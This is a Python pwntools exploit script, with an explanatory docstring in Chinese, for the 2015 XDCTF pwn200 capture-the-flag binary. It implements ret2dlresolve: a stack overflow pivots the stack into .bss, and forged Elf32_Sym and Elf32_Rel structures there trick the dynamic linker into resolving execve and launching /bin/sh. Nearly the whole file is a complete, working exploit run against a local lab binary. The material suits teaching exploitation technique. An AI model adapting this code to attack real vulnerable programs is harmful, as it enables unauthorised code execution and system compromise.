#!/usr/bin/env python3
"""ret2dlresolve（2015-XDCTF-pwn200 原题，32 位，glibc 2.23）。

背景
    pwn200 的 vuln() 把 256 字节读进栈上的缓冲区，缓冲区到返回地址偏移 0x70；
    程序里既没有 system，也没有 "/bin/sh"，但它是 Partial RELRO + lazy binding，
    还可以走 plt0 的 _dl_runtime_resolve。

    动态链接器解析函数的过程是：
        _dl_runtime_resolve(link_map, reloc_index)
          -> _dl_fixup：.rel.plt + reloc_index 找到 Elf32_Rel
          -> .dynsym + (r_info >> 8) * 16 找到 Elf32_Sym
          -> .dynstr + st_name 找到函数名
          -> 在 libc 里查符号，把结果写到 r_offset，再跳过去
    这些结构都可以在 .bss 里伪造一份，于是不需要泄漏 libc，也能让链接器
    替我们解析 execve —— 这就是 ret2dlresolve。

两阶段
    1. 第一次溢出只够写一条链，所以先用 ROP 调 read(0, BASE, 0x400)，把
       第二段链和伪造结构写进 .bss；read 返回后用 leave; ret 把栈迁移到 BASE：
           [0x6c 填充][saved ebp = BASE-4][read@plt][leave;ret][0][BASE][0x400]
    2. 第二段链从 BASE 开始：
           [plt0][reloc_index][fake_ret]["/bin/sh"][0][0]
       链接器解析出 execve，然后以 "/bin/sh" 为参数调用它。

伪造结构（BASE = .bss + 0x800 = 0x804a828）
    0x804a928  "execve\\0"
    0x804a93c  Elf32_Sym：st_name=0x26bc, st_info=0x12, 其余 0
    0x804a94c  Elf32_Rel：r_offset=0x804aa28, r_info=0x27707
    0x804ab28  "/bin/sh\\0"

运行环境
    原版 binary 的 PT_INTERP 指向 /lib/ld-linux.so.2；为了跟随原题的 glibc 2.23，
    用配套的 loader 显式启动（不修改二进制）：
        ./ld-2.23.so --library-path . ./main_partial_relro_32

运行：python src/exp_rop/ret2dlresolve.py（或 .venv/bin/python）
"""

import time
from pathlib import Path

from pwn import ELF, context, flat, log, p16, p32, p8, process

ROOT = Path(__file__).resolve().parents[2]
LAB = ROOT / "ret" / "xdctf-pwn200"
BIN = LAB / "main_partial_relro_32"
LOADER = LAB / "ld-2.23.so"
LIBC_PATH = LAB / "libc.so.6"

OFFSET = 0x70            # buf -> 返回地址
SAVED_EBP_OFF = 0x6C     # saved ebp 在 payload 里的位置
LEAVE_RET = 0x8048465    # leave ; ret，用来把栈迁移到 .bss
BANNER = b"Welcome to XDCTF2015~!\n"

NAME_OFF = 0x100         # 伪造字符串相对 BASE 的偏移
BINSH_OFF = 0x300        # "/bin/sh" 相对 BASE 的偏移
R_OFF_OFF = 0x200        # 假重定位项写解析结果的位置
STAGE2_SIZE = 0x400

context.arch = "i386"
context.log_level = "info"


def align_relative(addr: int, base: int, size: int) -> int:
    """把 addr 向上对齐到 base + k*size。"""
    return addr + (-(addr - base)) % size


def build_stage2(elf: ELF, base: int) -> bytes:
    """构造第二段链 + 伪造的 Elf32_Sym / Elf32_Rel / 字符串。"""
    plt0 = elf.get_section_by_name(".plt").header.sh_addr
    jmprel = elf.get_section_by_name(".rel.plt").header.sh_addr
    dynsym = elf.get_section_by_name(".dynsym").header.sh_addr
    dynstr = elf.get_section_by_name(".dynstr").header.sh_addr
    versym = elf.dynamic_value_by_tag("DT_VERSYM")

    name = b"execve\x00"
    name_addr = base + NAME_OFF
    sym_addr = align_relative(name_addr + len(name), dynsym, 16)
    sym_index = (sym_addr - dynsym) // 16
    rel_addr = sym_addr + 16
    reloc_index = rel_addr - jmprel
    r_info = ((sym_index << 8) | 7) & 0xFFFFFFFF   # R_386_JMP_SLOT
    st_name = (name_addr - dynstr) & 0xFFFFFFFF
    binsh_addr = base + BINSH_OFF
    r_offset = base + R_OFF_OFF

    slot = versym + 2 * sym_index
    slot_value = int.from_bytes(elf.read(slot, 2), "little")
    if slot_value != 0:
        raise RuntimeError(f"versym 槽 {slot:#x} = {slot_value:#x}，需要先处理版本表")
    log.info("plt0=%#x reloc_index=%#x sym=%#x index=%#x versym[%#x]=0",
             plt0, reloc_index, sym_addr, sym_index, slot)

    sym = flat(p32(st_name), p32(0), p32(0), p8(0x12), p8(0), p16(0))
    rel = flat(p32(r_offset), p32(r_info))

    stage2 = bytearray(b"\x00" * STAGE2_SIZE)
    stage2[0:4] = p32(plt0)
    stage2[4:8] = p32(reloc_index)
    stage2[8:12] = p32(0xDEADBEEF)     # execve 的“返回地址”，成功时用不到
    stage2[12:16] = p32(binsh_addr)
    stage2[16:20] = p32(0)             # argv = NULL
    stage2[20:24] = p32(0)             # envp = NULL
    stage2[NAME_OFF:NAME_OFF + len(name)] = name
    stage2[sym_addr - base:sym_addr - base + 16] = sym
    stage2[rel_addr - base:rel_addr - base + 8] = rel
    stage2[BINSH_OFF:BINSH_OFF + 8] = b"/bin/sh\x00"
    return bytes(stage2)


def main() -> None:
    for path in (BIN, LOADER, LIBC_PATH):
        if not path.exists():
            raise SystemExit(f"缺少文件：{path}，请检查 ret/xdctf-pwn200")

    elf = ELF(str(BIN), checksec=False)
    read_plt = elf.plt["read"]
    base = elf.bss() + 0x800
    if base // 0x1000 != elf.bss() // 0x1000:
        raise RuntimeError("BASE 跨页了，换一个偏移")
    if elf.read(LEAVE_RET, 2) != b"\xc9\xc3":
        raise RuntimeError("LEAVE_RET 处不是 leave; ret")

    log.info("read@plt=%#x base=%#x bss=%#x", read_plt, base, elf.bss())

    stage2 = build_stage2(elf, base)
    stage1 = flat(
        b"a" * SAVED_EBP_OFF,
        base - 4,          # 让 leave;ret 迁移到 BASE
        read_plt,
        LEAVE_RET,
        0, base, STAGE2_SIZE,   # read(0, BASE, 0x400)
    )

    p = process([str(LOADER), "--library-path", str(LAB), str(BIN)])
    p.recvuntil(BANNER)
    p.send(stage1)
    time.sleep(0.5)        # 等 ROP 里的 read 阻塞住
    p.send(stage2)
    p.interactive()


if __name__ == "__main__":
    main()
